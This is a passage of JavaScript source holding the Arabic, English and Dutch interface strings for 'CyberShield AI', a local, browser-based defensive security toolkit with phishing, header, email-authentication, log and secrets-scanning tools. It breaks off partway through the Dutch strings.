/* CyberShield AI — main application (extracted from index.html for strict CSP: script-src 'self') */
"use strict";
/* ================= i18n ================= */
var LANG = "ar";
var I18N = {
ar:{
 skip:"تخطَّ إلى المحتوى", tagline:"مجموعة أدوات أمنية دفاعية محلية",
 heroTitle:'دافع عن نفسك رقمياً — <span class="accent">دون أن تغادر بياناتك متصفحك</span>',
 heroLead:"CyberShield AI مجموعة أدوات أمنية دفاعية تعمل بالكامل داخل متصفحك: مساعد دفاعي محلي، تحليل روابط التصيّد، فحص ترويسات الأمان، التحقق من مصادقة البريد، تحليل السجلات، كشف الأسرار المسرّبة، وأدوات تحصين عملية.",
 priv1:"معالجة محلية على الجهاز", priv2:"يعمل دون اتصال — لا إرسال بيانات", priv3:"بلا تتبع أو إرسال بيانات خارجية", priv4:"صفر متعقّبات", priv5:"صفر مكتبات خارجية (CDN)",
 ctaAssistant:"اسأل المساعد الدفاعي", ctaPhishing:"افحص رابطاً مشبوهاً", ctaChecklist:"ابدأ قائمة التحصين",
 ctaDownload:"⬇ تحميل / تثبيت التطبيق",
 dlTitle:"التحميل والتثبيت", dlSub:"ثلاث طرق للحصول على CyberShield AI — اختر ما يناسب جهازك.",
 dlPhoneT:"📱 على الهاتف (تطبيق PWA)", dlPhone:"ثبّته على شاشتك الرئيسية وسيعمل كتطبيق كامل دون إنترنت:",
 dlAndroid:"أندرويد Chrome: النقاط الثلاث ⋮ ← «تثبيت التطبيق» أو «الإضافة إلى الشاشة الرئيسية»",
 dlSamsung:"سامسونج إنترنت: القائمة ☰ ← «إضافة الصفحة إلى» ← «الشاشة الرئيسية»",
 dlIos:"آيفون Safari: زر المشاركة ← «الإضافة إلى الشاشة الرئيسية»",
 dlOffline:"بعد التثبيت يعمل 100% دون اتصال، وتبقى كل بياناتك على جهازك.",
 dlInstallBtn:"تثبيت التطبيق الآن",
 dlCliT:"💻 سطر الأوامر (CLI)", dlCli:"للطرفية وCI — بدون أي تبعيات، يتطلب Node 18 أو أحدث:",
 dlZipT:"📦 تحميل الملفات (zip / tgz)", dlZip:"حمّل حزمة التطبيق (zip) أو حزمة CLI ‏(tgz) من أحدث إصدار على GitHub:",
 dlZipBtn:"تحميل من أحدث إصدار ↗",
 navCore:"الأدوات الأساسية", navExtra:"أدوات إضافية",
 tab_assistant:"المساعد", tab_phishing:"التصيّد", tab_headers:"الترويسات", tab_email:"البريد", tab_logs:"السجلات", tab_secrets:"الأسرار الحساسة", tab_sectxt:"security.txt", tab_toolkit:"مولّدات وتجزئة", tab_checklist:"قائمة التحصين", tab_playbook:"خطة الاستجابة", tab_guides:"الأدلة", tab_about:"حول",
 gdpr:"GDPR/AVG المادتان 5 و25 · لا تغادر أي بيانات شخصية هذا المتصفح",
 offlineNote:"يعمل دون اتصال: بعد أول تحميل تعمل كل الفحوصات من الذاكرة المحلية على جهازك، ولا يحتاج أي فحص في هذا التطبيق إلى شبكة. جلب ترويسات موقع حي متاح فقط في CLI بأمر صريح منك.",
 footNote:"كل الأدوات تعمل محلياً في متصفحك. صفر ملفات تعريف ارتباط، صفر متعقّبات، ولا تُرسل أي بيانات إلى أي مكان.",
 copied:"تم النسخ إلى الحافظة ✓", copyFail:"تعذّر النسخ التلقائي — انسخ يدوياً", copy:"نسخ",
 analyze:"حلّل", clear:"مسح", sampleBad:"جرّب مثالاً خطيراً", sampleGood:"جرّب مثالاً آمناً", sample:"حمّل مثالاً",
 emptyInput:"الصق شيئاً أولاً ثم اضغط «حلّل» — أو جرّب أحد الأمثلة الجاهزة.",
 howScore:"كيف يُحسب هذا المؤشر؟ (درجة قابلة للتفسير)", nextSteps:"الخطوات التالية العملية", findings:"النتائج", scoreOf:"من 100",
 sev_CRITICAL:"حرج", sev_HIGH:"عالٍ", sev_MEDIUM:"متوسط", sev_LOW:"منخفض", sev_MINIMAL:"ضئيل", sev_INFO:"معلومة",
 /* assistant */
 asTitle:"المساعد الدفاعي الذكي", asSub:"اسأل عن التحصين، فرز التصيّد، الاستجابة للحوادث، والبرمجة الآمنة. تُولَّد الردود محلياً في متصفحك.",
 asNotice:"كل التحليل يعمل في هذا المتصفح. لا يُرفع أي شيء. صفر ملفات تعريف ارتباط، صفر متعقّبات، صفر مكتبات خارجية.",
 asHonest:"مساعد محلي قائم على قواعد وأنماط وتقييم قابل للتفسير (heuristic) — لا نموذج تعلم آلي، ولا — ليس نموذج ذكاء اصطناعي متصلاً بالإنترنت، ولا يرسل أسئلتك إلى أي مكان.",
 asWelcome:"مرحباً. أنا مساعد دفاعي محلي قائم على قواعد مدمجة. اسألني عن كلمات المرور والمصادقة الثنائية، التصيّد، تحصين الواي فاي والراوتر، النسخ الاحتياطي، الاستجابة للحوادث، أو البرمجة الآمنة. أقدّم إرشادات دفاعية فقط، وأرفض طلبات الاختراق والبرمجيات الخبيثة.",
 asLabel:"سؤالك الدفاعي", asPh:"مثال: كيف أؤمّن شبكة الواي فاي في المنزل؟", asSend:"إرسال", asClear:"مسح المحادثة", asYou:"أنت", asBot:"المساعد الدفاعي",
 asTopics:"مواضيع مقترحة",
 /* phishing */
 phTitle:"مؤشر اشتباه التصيد (0–100)", phSub:"الصق رسالة بريد أو نصاً أو رابطاً مشبوهاً. معالجة محلية على الجهاز دون إرسال بيانات — المؤشر تقدير قابل للتفسير، لا حكم قاطع.",
 phLabel:"النص أو الرابط المشبوه", phPh:"الصق هنا الرسالة أو الرابط المشبوه…",
 phHow:"تُجمع نقاط من إشارات ثابتة لا تعتمد على لغة الواجهة: عنوان IP بدل اسم النطاق، ترميز Punycode، بروتوكول HTTP، علامة @، نطاقات فرعية كثيرة، امتدادات نطاق مشبوهة، انتحال علامة تجارية، لغة استعجال (تُفحص بالعربية والإنجليزية والهولندية دائماً)، وطلب بيانات اعتماد. النتيجة نفسها لنفس الإدخال مهما كانت لغة الواجهة.",
 phVerdictBad:"يبدو هذا تصيّداً على الأرجح — لا تنقر ولا تُدخل أي بيانات.", phVerdictMid:"فيه مؤشرات مقلقة — تحقّق من المرسل عبر قناة أخرى قبل أي إجراء.", phVerdictGood:"لا مؤشرات تصيّد واضحة، لكن ابقَ حذراً وتحقق دائماً من النطاق.",
 /* headers */
 hdTitle:"محلّل ترويسات الأمان", hdSub:"الصق ترويسات استجابة HTTP لموقعك، وسنفحص ترويسات الأمان (Security Headers) بأوزان موثقة ونعطيك إصلاحات جاهزة.",
 hdLabel:"ترويسات الاستجابة", hdPh:"Content-Security-Policy: default-src 'self'\nStrict-Transport-Security: max-age=31536000\n…",
 hdHow:"درجة موزونة مطابقة لأداة CLI تماماً: CSP ‏25، HSTS ‏20، X-Content-Type-Options ‏15، منع التضمين 15، Referrer-Policy ‏10، Permissions-Policy ‏10، ومكافأة عزل عبر الأصول 5. التقدير: A من 90، B من 75، C من 60، D من 40، وF أقل من ذلك.",
 hdGrade:"التقدير", hdPresent:"موجودة", hdMissing:"مفقودة", hdFix:"مقتطفات الإصلاح الجاهزة",
 /* email */
 emTitle:"مصادقة البريد (SPF / DKIM / DMARC)", emSub:"الصق ترويسات رسالة بريد (أو نتائج Authentication-Results) لفحوصات SPF / DKIM / DMARC وتطابق النطاقات — دون استعلام DNS حي.",
 emLabel:"ترويسات البريد", emPh:"From: …\nReturn-Path: …\nAuthentication-Results: spf=fail dkim=none dmarc=fail …",
 emHow:"نفحص نتائج SPF وDKIM وDMARC المعلنة في الترويسات، ونقارن نطاق From مع Return-Path وReply-To. فشل المصادقة أو اختلاف النطاقات مؤشر قوي على الانتحال.",
 /* logs */
 lgTitle:"تحليل السجلات وروابط MITRE ATT&CK", lgSub:"الصق أسطر سجلات (خادم، مصادقة، جدار ناري) وسنصنّف الأحداث مع روابط MITRE ATT&CK المحتملة.",
 lgLabel:"أسطر السجل", lgPh:"الصق أسطر السجل هنا، سطراً لكل حدث…",
 lgHow:"تُطابَق كل سطر مع أنماط معروفة: محاولات تسجيل دخول فاشلة متكررة (T1110)، دخول ناجح بعد فشل (T1078)، إنشاء حساب (T1136)، PowerShell مشبوه (T1059.001)، تعطيل الدفاعات (T1562.001)، نقل بيانات كبير (T1041) وغيرها.",
 lgEvents:"حدثاً مصنّفاً", lgNone:"لم نجد أنماطاً معروفة في هذه الأسطر. جرّب المثال أو الصق سجلات مصادقة/نظام.",
 /* secrets */
 scTitle:"فاحص الأسرار الحساسة وقوة كلمة المرور", scSub:"الصق كوداً أو ملف إعدادات أو نصاً لفحصه بحثاً عن مفاتيح/رموز وصول وبيانات حساسة. تُقنَّع النتائج جزئياً ولا تغادر جهازك.",
 scLabel:"النص المراد فحصه", scPh:"الصق الكود أو النص هنا…",
 scHow:"نبحث عن أنماط معروفة: مفاتيح AWS وGitHub وStripe وGoogle وSlack، رموز JWT، المفاتيح الخاصة، وكلمات مرور مكتوبة صراحة. أي سر يظهر في كود أو سجل يجب اعتباره مكشوفاً وتدويره فوراً.",
 scClean:"لم نرصد مؤشرات لبيانات حساسة معروفة الأنماط في هذا النص. تذكّر: غياب النتائج لا يضمن خلوّه من كل سر.",
 pwTitle:"فحص قوة كلمة المرور", pwLabel:"كلمة المرور (لا تغادر متصفحك)", pwPh:"اكتب كلمة مرور لفحصها محلياً…",
 show:"إظهار", hide:"إخفاء", pwEntropy:"الإنتروبيا التقريبية", pwBits:"بت",
 pwHow:"تُقدَّر الإنتروبيا من طول كلمة المرور وحجم مجموعة الأحرف المستخدمة، مع خصومات للأنماط المتكررة والمتسلسلة والكلمات الشائعة. 60 بت فأكثر جيد، و80 بت فأكثر ممتاز لعبارة مرور.",
 /* sectxt */
 stTitle:"security.txt — تحقق وإنشاء (RFC 9116)", stSub:"تحقق من ملف security.txt موجود، أو أنشئ واحداً جديداً لموقعك مع معاينة مباشرة.",
 stValidate:"وضع التحقق", stGenerate:"وضع الإنشاء",
 stValLabel:"محتوى security.txt", stValPh:"Contact: mailto:security@example.com\nExpires: 2027-01-01T00:00:00.000Z\n…",
 stHow:"وفق RFC 9116: حقلا Contact وExpires إلزاميان، ويجب ألا يتجاوز تاريخ الانتهاء سنة واحدة. الحقول الاختيارية (Encryption وPreferred-Languages وCanonical وPolicy وAcknowledgments) ترفع النتيجة.",
 stContact:"جهة الاتصال (Contact) *", stExpires:"تاريخ الانتهاء (Expires) *", stEncryption:"رابط مفتاح التشفير (Encryption)", stLangs:"اللغات المفضلة (Preferred-Languages)", stCanonical:"الرابط الأساسي (Canonical)", stPolicy:"رابط سياسة الإفصاح (Policy)", stAck:"رابط الشكر (Acknowledgments)",
 stPreview:"معاينة مباشرة", stCopyFile:"نسخ الملف", stDownload:"تنزيل security.txt",
 /* toolkit */
 tkTitle:"مولّد كلمات المرور والتجزئة", tkSub:"أدوات تشفير محلية: توليد كلمات مرور قوية بعشوائية آمنة، وحساب تجزئات SHA عبر WebCrypto.",
 genTitle:"مولّد كلمات مرور قوية", genLen:"الطول", genLower:"أحرف صغيرة", genUpper:"أحرف كبيرة", genDigits:"أرقام", genSymbols:"رموز", genBtn:"ولّد كلمة مرور",
 hashTitle:"مولّد التجزئة (Hash)", hashLabel:"النص المراد تجزئته", hashPh:"اكتب أو الصق النص هنا…", hashBtn:"احسب التجزئات",
 hashNote:"تُحسب التجزئة محلياً عبر WebCrypto. التجزئة ليست تشفيراً: لا تستخدم SHA وحدها لحفظ كلمات المرور، بل خوارزميات مخصصة مثل Argon2id أو bcrypt.",
 /* checklist */
 clTitle:"قائمة التحصين التفاعلية", clSub:"علّم ما أنجزته في حساباتك وأجهزتك وشبكتك ونسخك الاحتياطية، وتابع تقدّمك. لا يُحفظ شيء خارج هذه الجلسة.",
 clDone:"أنجزت", clOf:"من", clReset:"إعادة تعيين القائمة",
 clMsg0:"ابدأ بأهم خطوة: المصادقة الثنائية على بريدك الرئيسي.", clMsg50:"تقدّم جيد — أكمل البنود المتبقية خاصة النسخ الاحتياطي.", clMsg90:"تحصين ممتاز! راجع القائمة كل بضعة أشهر.", clMsg100:"اكتمل التحصين الأساسي 🎉 حافظ على التحديثات وراجع دورياً.",
 /* playbook */
 pbTitle:"خطة الاستجابة للحوادث", pbSub:"خطوات عملية مرتبة لثلاثة سيناريوهات شائعة. اتبعها بالترتيب وعلّم كل خطوة تنجزها.",
 pbReset:"إعادة تعيين الخطوات",
 /* guides */
 gdTitle:"أدلة دفاعية مختصرة", gdSub:"مرجع سريع لأهم ممارسات الحماية اليومية — اضغط أي دليل لفتحه.",
 /* about */
 abTitle:"حول CyberShield AI", abSub:"أدوات دفاعية محلية بالكامل، مصممة بخصوصية منذ الأساس.",
 abPrivacyT:"الخصوصية بالتصميم", abPrivacy:"كل التحليل يعمل داخل متصفحك. لا خوادم، لا حسابات، لا ملفات تعريف ارتباط، لا متعقّبات، ولا مكتبات خارجية. يمكنك حفظ الصفحة واستخدامها دون اتصال. ما تلصقه هنا — كلمات مرور، سجلات، أسرار — لا يغادر جهازك أبداً.",
 abStdT:"المعايير والمراجع", abStd:"تستند الإرشادات إلى ممارسات معروفة من OWASP وMITRE ATT&CK وNIST CSF 2.0 وCIS Controls v8 وRFC 9116.",
 abAccT:"إمكانية الوصول", abAcc:"واجهة بثلاث لغات (العربية مع RTL كامل، الإنجليزية، الهولندية)، تنقّل بلوحة المفاتيح، أدوار تبويبات لقارئات الشاشة، تباين ألوان عالٍ، ورابط تخطٍّ إلى المحتوى.",
 abLicT:"الترخيص وإخلاء المسؤولية", abLic:"مشروع مفتوح المصدر برخصة MIT، من تطوير Aseel Al-Rusabi (Gouda, Netherlands). النتائج إرشادية تعليمية وليست بديلاً عن تدقيق أمني احترافي. المساعد محلي قائم على قواعد معرفية مدمجة، ويقدّم إرشادات دفاعية فقط.",
 exportEmpty:"شغّل أداة واحدة على الأقل أولاً، ثم صدّر النتائج.", exportDone:"تم تنزيل ملف التصدير ✓"
},
en:{
 skip:"Skip to content", tagline:"Local defensive cybersecurity toolkit",
 heroTitle:'Defend yourself online — <span class="accent">without your data ever leaving your browser</span>',
 heroLead:"CyberShield AI is a defensive security toolkit that runs entirely in your browser: a local defensive assistant, phishing analysis, security-header checks, email authentication, log analysis, leaked-secret scanning, and practical hardening tools.",
 priv1:"Local processing on your device", priv2:"Works offline — no data sent", priv3:"Zero telemetry, no trackers", priv4:"Zero trackers", priv5:"Zero third-party CDNs",
 ctaAssistant:"Ask the defensive assistant", ctaPhishing:"Check a suspicious link", ctaChecklist:"Start the hardening checklist",
 ctaDownload:"⬇ Download / Install the app",
 dlTitle:"Download & install", dlSub:"Three ways to get CyberShield AI — pick what fits your device.",
 dlPhoneT:"📱 On your phone (PWA app)", dlPhone:"Install it on your home screen and it works as a full app, offline:",
 dlAndroid:"Android Chrome: ⋮ menu → “Install app” or “Add to Home screen”",
 dlSamsung:"Samsung Internet: ☰ menu → “Add page to” → “Home screen”",
 dlIos:"iPhone Safari: Share button → “Add to Home Screen”",
 dlOffline:"After installing it works 100% offline, and all your data stays on your device.",
 dlInstallBtn:"Install the app now",
 dlCliT:"💻 Command line (CLI)", dlCli:"For terminal and CI — zero dependencies, requires Node 18+:",
 dlZipT:"📦 Download files (zip / tgz)", dlZip:"Download the app bundle (zip) or CLI package (tgz) from the latest GitHub release:",
 dlZipBtn:"Download from latest release ↗",
 navCore:"Core tools", navExtra:"More tools",
 tab_assistant:"Assistant", tab_phishing:"Phishing", tab_headers:"Headers", tab_email:"Email", tab_logs:"Logs", tab_secrets:"Secrets", tab_sectxt:"security.txt", tab_toolkit:"Generator & Hash", tab_checklist:"Hardening checklist", tab_playbook:"Incident playbook", tab_guides:"Guides", tab_about:"About",
 gdpr:"GDPR/AVG Art. 5 & 25 · no personal data leaves this browser",
 offlineNote:"Works offline: after the first load every check runs from the local cache on your device; no check in this app needs a network. Fetching a live site's headers is CLI-only, on your explicit command.",
 footNote:"Every tool runs locally in your browser. Zero cookies, zero trackers, and nothing is sent anywhere.",
 copied:"Copied to clipboard ✓", copyFail:"Automatic copy failed — copy manually", copy:"Copy",
 analyze:"Analyze", clear:"Clear", sampleBad:"Try a dangerous sample", sampleGood:"Try a safe sample", sample:"Load sample",
 emptyInput:"Paste something first, then press Analyze — or try one of the ready-made samples.",
 howScore:"How is this indicator calculated? (explainable score)", nextSteps:"Practical next steps", findings:"Findings", scoreOf:"/ 100",
 sev_CRITICAL:"CRITICAL", sev_HIGH:"HIGH", sev_MEDIUM:"MEDIUM", sev_LOW:"LOW", sev_MINIMAL:"MINIMAL", sev_INFO:"INFO",
 asTitle:"Defensive AI Assistant", asSub:"Ask about hardening, phishing triage, incident response, and secure coding. Replies are generated locally in your browser.",
 asNotice:"All analysis runs in this browser. Nothing is uploaded. Zero cookies, zero trackers, zero third-party CDNs.",
 asHonest:"A local rule-based/heuristic assistant with explainable scoring — no ML model. A local rule-based assistant with a built-in knowledge base — not a cloud AI model, and your questions are never sent anywhere.",
 asWelcome:"Welcome. I am a local, rule-based defensive assistant. Ask me about passwords & MFA, phishing, home Wi-Fi/router hardening, backups, incident response, or secure coding. I give defensive guidance only and refuse hacking and malware requests.",
 asLabel:"Your defensive question", asPh:"Example: How do I secure my home Wi-Fi?", asSend:"Send", asClear:"Clear chat", asYou:"You", asBot:"Defensive assistant",
 asTopics:"Suggested topics",
 phTitle:"Phishing indicator (0–100)", phSub:"Paste a suspicious email, text, or URL. Local processing on your device — an explainable estimate, not a definitive verdict.",
 phLabel:"Suspicious text or URL", phPh:"Paste the suspicious message or URL here…",
 phHow:"Points come from language-independent signals: raw IP host, punycode, plain HTTP, @ sign, many subdomains, suspicious TLDs, brand impersonation, urgency language (always checked in English, Arabic, and Dutch), and credential requests. The same input always gets the same score, whatever the UI language.",
 phVerdictBad:"This looks like phishing — do not click and do not enter any data.", phVerdictMid:"Worrying indicators present — verify the sender via another channel before acting.", phVerdictGood:"No clear phishing indicators, but stay alert and always check the domain.",
 hdTitle:"Security headers analyzer", hdSub:"Paste your site's HTTP response headers; we grade security headers with documented weights and give ready-to-use fixes.",
 hdLabel:"Response headers", hdPh:"Content-Security-Policy: default-src 'self'\nStrict-Transport-Security: max-age=31536000\n…",
 hdHow:"Weighted score, identical to the CLI: CSP 25, HSTS 20, X-Content-Type-Options 15, framing 15, Referrer-Policy 10, Permissions-Policy 10, cross-origin isolation bonus 5. Grades: A from 90, B from 75, C from 60, D from 40, F below that.",
 hdGrade:"Grade", hdPresent:"Present", hdMissing:"Missing", hdFix:"Ready fix snippets",
 emTitle:"Email authentication (SPF / DKIM / DMARC)", emSub:"Paste email headers (or Authentication-Results) to check SPF, DKIM, DMARC, and domain alignment.",
 emLabel:"Email headers", emPh:"From: …\nReturn-Path: …\nAuthentication-Results: spf=fail dkim=none dmarc=fail …",
 emHow:"We read the SPF/DKIM/DMARC results declared in the headers and compare the From domain with Return-Path and Reply-To. Authentication failure or domain mismatch is a strong spoofing indicator.",
 lgTitle:"Log analysis & MITRE ATT&CK links", lgSub:"Paste log lines (server, auth, firewall) and we classify events with likely MITRE ATT&CK links.",
 lgLabel:"Log lines", lgPh:"Paste log lines here, one event per line…",
 lgHow:"Each line is matched against known patterns: repeated failed logins (T1110), success after failures (T1078), account creation (T1136), suspicious PowerShell (T1059.001), impairing defenses (T1562.001), large data transfer (T1041), and more.",
 lgEvents:"classified events", lgNone:"No known patterns found in these lines. Try the sample or paste auth/system logs.",
 scTitle:"Secrets scanner & password strength", scSub:"Paste code, config, or text to scan for exposed keys, tokens, and sensitive data. Every secret is partially masked and never leaves your browser.",
 scLabel:"Text to scan", scPh:"Paste code or text here…",
 scHow:"We look for known patterns: AWS, GitHub, Stripe, Google, and Slack keys, JWTs, private keys, and hard-coded passwords. Any secret that appears in code or logs must be treated as exposed and rotated immediately.",
 scClean:"No indicators of known sensitive-data patterns found in this text. Note: no findings does not guarantee it is free of every secret.",
 pwTitle:"Password strength check", pwLabel:"Password (never leaves your browser)", pwPh:"Type a password to check it locally…",
 show:"Show", hide:"Hide", pwEntropy:"Approximate entropy", pwBits:"bits",
 pwHow:"Entropy is estimated from length and character-pool size, with penalties for repeated/sequential patterns and common words. 60+ bits is good; 80+ bits is excellent for a passphrase.",
 stTitle:"security.txt — validate & generate (RFC 9116)", stSub:"Validate an existing security.txt, or generate a new one for your site with a live preview.",
 stValidate:"Validate mode", stGenerate:"Generate mode",
 stValLabel:"security.txt content", stValPh:"Contact: mailto:security@example.com\nExpires: 2027-01-01T00:00:00.000Z\n…",
 stHow:"Per RFC 9116: Contact and Expires are required, and Expires must be less than one year ahead. Optional fields (Encryption, Preferred-Languages, Canonical, Policy, Acknowledgments) raise the score.",
 stContact:"Contact *", stExpires:"Expires *", stEncryption:"Encryption key URL", stLangs:"Preferred-Languages", stCanonical:"Canonical URL", stPolicy:"Disclosure policy URL", stAck:"Acknowledgments URL",
 stPreview:"Live preview", stCopyFile:"Copy file", stDownload:"Download security.txt",
 tkTitle:"Password generator & hashing", tkSub:"Local crypto tools: generate strong passwords with secure randomness, and compute SHA hashes via WebCrypto.",
 genTitle:"Strong password generator", genLen:"Length", genLower:"Lowercase", genUpper:"Uppercase", genDigits:"Digits", genSymbols:"Symbols", genBtn:"Generate password",
 hashTitle:"Hash generator", hashLabel:"Text to hash", hashPh:"Type or paste text here…", hashBtn:"Compute hashes",
 hashNote:"Hashes are computed locally via WebCrypto. Hashing is not encryption: never store passwords with plain SHA — use Argon2id or bcrypt.",
 clTitle:"Interactive hardening checklist", clSub:"Tick off what you have done across accounts, devices, network, and backups, and track your progress. Nothing is stored beyond this session.",
 clDone:"Done", clOf:"of", clReset:"Reset checklist",
 clMsg0:"Start with the most important step: MFA on your main email.", clMsg50:"Good progress — finish the rest, especially backups.", clMsg90:"Excellent hardening! Review the list every few months.", clMsg100:"Core hardening complete 🎉 Keep updating and review periodically.",
 pbTitle:"Incident response playbook", pbSub:"Ordered, practical steps for three common scenarios. Follow them in order and tick each step as you complete it.",
 pbReset:"Reset steps",
 gdTitle:"Concise defensive guides", gdSub:"A quick reference for everyday protection — tap any guide to open it.",
 abTitle:"About CyberShield AI", abSub:"Fully local defensive tools, private by design.",
 abPrivacyT:"Privacy by design", abPrivacy:"All analysis runs inside your browser. No servers, no accounts, no cookies, no trackers, no third-party libraries. You can save this page and use it offline. Whatever you paste here — passwords, logs, secrets — never leaves your device.",
 abStdT:"Standards & references", abStd:"Guidance follows established practice from OWASP, MITRE ATT&CK, NIST CSF 2.0, CIS Controls v8, and RFC 9116.",
 abAccT:"Accessibility", abAcc:"Three languages (Arabic with full RTL, English, Dutch), keyboard navigation, tab roles for screen readers, high-contrast colors, and a skip-to-content link.",
 abLicT:"License & disclaimer", abLic:"Open source under the MIT license, by Aseel Al-Rusabi (Gouda, Netherlands). Results are educational guidance, not a substitute for a professional security audit. The assistant is a local rule-based knowledge base and gives defensive guidance only.",
 exportEmpty:"Run at least one tool first, then export the results.", exportDone:"Export file downloaded ✓"
},
nl:{
 skip:"Ga naar inhoud", tagline:"Lokale defensieve cybersecurity-toolkit",
 heroTitle:'Verdedig jezelf online — <span class="accent">zonder dat je gegevens je browser verlaten</span>',
 heroLead:"CyberShield AI is een defensieve security-toolkit die volledig in je browser draait: een lokale defensieve assistent, phishinganalyse, controle van security-headers, e-mailauthenticatie, loganalyse, secrets-scanning (API-sleutels, tokens) en praktische hardening-tools.",
 priv1:"Lokale verwerking op je apparaat", priv2:"Werkt offline — geen data verstuurd", priv3:"Geen telemetrie of trackers", priv4:"Nul cookies", priv5:"Nul externe CDN's",
 ctaAssistant:"Vraag de defensieve assistent", ctaPhishing:"Controleer een verdachte link", ctaChecklist:"Start de hardening-checklist",
 ctaDownload:"⬇ Download / installeer de app",
 dlTitle:"Downloaden & installeren", dlSub:"Drie manieren om CyberShield AI te krijgen — kies wat bij je apparaat past.",
 dlPhoneT:"📱 Op je telefoon (PWA-app)", dlPhone:"Installeer het op je startscherm en het werkt als volledige app, offline:",
 dlAndroid:"Android Chrome: ⋮-menu → “App installeren” of “Toevoegen aan startscherm”",
 dlSamsung:"Samsung Internet: ☰-menu → “Pagina toevoegen aan” → “Startscherm”",
 dlIos:"iPhone Safari: deelknop → “Zet op beginscherm”",
 dlOffline:"Na installatie werkt het 100% offline en blijven al je gegevens op je apparaat.",
 dlInstallBtn:"Installeer de app nu",
 dlCliT:"💻 Commandoregel (CLI)", dlCli:"Voor terminal en CI — nul dependencies, vereist Node 18+:",
 dlZipT:"📦 Bestanden downloaden (zip / tgz)", dlZip:"Download de app-bundel (zip) of het CLI-pakket (tgz) van de nieuwste GitHub-release:",
 dlZipBtn:"Download van nieuwste release ↗",
 navCore:"Kerntools", navExtra:"Meer tools",
 tab_assistant:"Assistent", tab_phishing:"Phishing", tab_headers:"Headers", tab_email:"E-mail", tab_logs:"Logs", tab_secrets:"Secrets", tab_sectxt:"security.txt", tab_toolkit:"Generator & Hash", tab_checklist:"Hardening-checklist", tab_playbook:"Incident-playbook", tab_guides:"Gidsen", tab_about:"Over",
 gdpr:"GDPR/AVG art. 5 & 25 · geen persoonsgegevens verlaten deze browser",
 offlineNote:"Werkt offline: na de eerste keer laden draait elke controle vanuit de lokale cache op je apparaat; geen enkele controle in deze app heeft netwerk nodig. Headers van een live site ophalen kan alleen via de CLI, op jouw expliciete commando.",
 footNote:"Elke tool draait lokaal in je browser. Nul cookies, nul trackers, en er wordt niets ergens naartoe gestuurd.",
 copied:"Gekopieerd naar klembord ✓", copyFail:"Automatisch kopiëren mislukt — kopieer handmatig", copy:"Kopieer",
 analyze:"Analyseer", clear:"Wis", sampleBad:"Probeer een gevaarlijk voorbeeld", sampleGood:"Probeer een veilig voorbeeld", sample:"Laad voorbeeld",
 emptyInput:"Plak eerst iets en druk dan op Analyseer — of probeer een kant-en-klaar voorbeeld.",
 howScore:"Hoe wordt deze indicatie berekend? (verklaarbare score)", nextSteps:"Praktische vervolgstappen", findings:"Bevindingen", scoreOf:"/ 100",
 sev_CRITICAL:"KRITIEK", sev_HIGH:"HOOG", sev_MEDIUM:"GEMIDDELD", sev_LOW:"LAAG", sev_MINIMAL:"MINIMAAL", sev_INFO:"INFO",
 asTitle:"Defensieve AI-assistent", asSub:"Vraag over hardening, phishing-triage, incidentrespons en veilig programmeren. Antwoorden worden lokaal in je browser gegenereerd.",
 asNotice:"Alle analyse draait in deze browser. Er wordt niets geüpload. Nul cookies, nul trackers, nul externe CDN's.",
 asHonest:"Een lokale, regelgebaseerde/heuristische assistent met verklaarbare score — geen ML-model. Een lokale, regelgebaseerde assistent met ingebouwde kennis — geen cloud-AI-model, en je vragen worden nergens naartoe gestuurd.",
 asWelcome:"Welkom. Ik ben een lokale, regelgebaseerde defensieve assistent. Vraag me over wachtwoorden & MFA, phishing, wifi/router-hardening thuis, back-ups, incidentrespons of veilig programmeren. Ik geef alleen defensief advies en weiger hack- en malwareverzoeken.",
 asLabel:"Je defensieve vraag", asPh:"Voorbeeld: Hoe beveilig ik mijn wifi thuis?", asSend:"Verstuur", asClear:"Wis gesprek", asYou:"Jij", asBot:"Defensieve assistent",
 asTopics:"Voorgestelde onderwerpen",
 phTitle:"Phishing-indicatie (0–100)", phSub:"Plak een verdachte e-mail, tekst of URL. Lokale verwerking op je apparaat — geen data verstuurd. Een verklaarbare inschatting, geen definitief oordeel.",
 phLabel:"Verdachte tekst of URL", phPh:"Plak hier het verdachte bericht of de URL…",
 phHow:"Punten komen van taalonafhankelijke signalen: ruw IP-adres, punycode, plain HTTP, @-teken, veel subdomeinen, verdachte TLD's, merkimmitatie, urgentietaal (altijd gecontroleerd in Engels, Arabisch en Nederlands) en verzoeken om inloggegevens. Dezelfde invoer krijgt altijd dezelfde score, ongeacht de interfacetaal.",
 phVerdictBad:"Dit lijkt phishing — klik niet en voer geen gegevens in.", phVerdictMid:"Zorgwekkende indicatoren — verifieer de afzender via een ander kanaal voordat je iets doet.", phVerdictGood:"Geen duidelijke phishing-indicatoren, maar blijf alert en controleer altijd het domein.",
 hdTitle:"Security headers", hdSub:"Plak de HTTP-responseheaders van je site; wij beoordelen security headers met gedocumenteerde weging en geven kant-en-klare fixes.",
 hdLabel:"Responseheaders", hdPh:"Content-Security-Policy: default-src 'self'\nStrict-Transport-Security: max-age=31536000\n…",
 hdHow:"Gewogen score, identiek aan de CLI: CSP 25, HSTS 20, X-Content-Type-Options 15, framing 15, Referrer-Policy 10, Permissions-Policy 10, cross-origin-isolatiebonus 5. Cijfers: A vanaf 90, B vanaf 75, C vanaf 60, D vanaf 40, F daaronder.",
 hdGrade:"Cijfer", hdPresent:"Aanwezig", hdMissing:"Ontbreekt", hdFix:"Kant-en-klare fix-snippets",
 emTitle:"E-mailverificatie (SPF / DKIM / DMARC)", emSub:"Plak e-mailheaders (of Authentication-Results) voor SPF / DKIM / DMARC-controles en domeinalignment — geen live DNS-opvraging.",
 emLabel:"E-mailheaders", emPh:"From: …\nReturn-Path: …\nAuthentication-Results: spf=fail dkim=none dmarc=fail …",
 emHow:"We lezen de SPF/DKIM/DMARC-resultaten in de headers en vergelijken het From-domein met Return-Path en Reply-To. Authenticatiefalen of domeinmismatch is een sterke spoofing-indicator.",
 lgTitle:"Loganalyse & MITRE ATT&CK-koppelingen", lgSub:"Plak logregels (server, auth, firewall) en wij classificeren gebeurtenissen met waarschijnlijke MITRE ATT&CK-koppelingen.",
 lgLabel:"Logregels", lgPh:"Plak hier logregels, één gebeurtenis per regel…",
 lgHow:"Elke regel wordt gematcht met bekende patronen: herhaalde mislukte logins (T1110), succes na mislukkingen (T1078), accountaanmaak (T1136), verdachte PowerShell (T1059.001), uitschakelen van verdediging (T1562.001), grote datatransfer (T1041) en meer.",
 lgEvents:"geclassificeerde gebeurtenissen", lgNone:"Geen bekende patronen gevonden in deze regels. Probeer het voorbeeld of plak auth-/systeemlogs.",
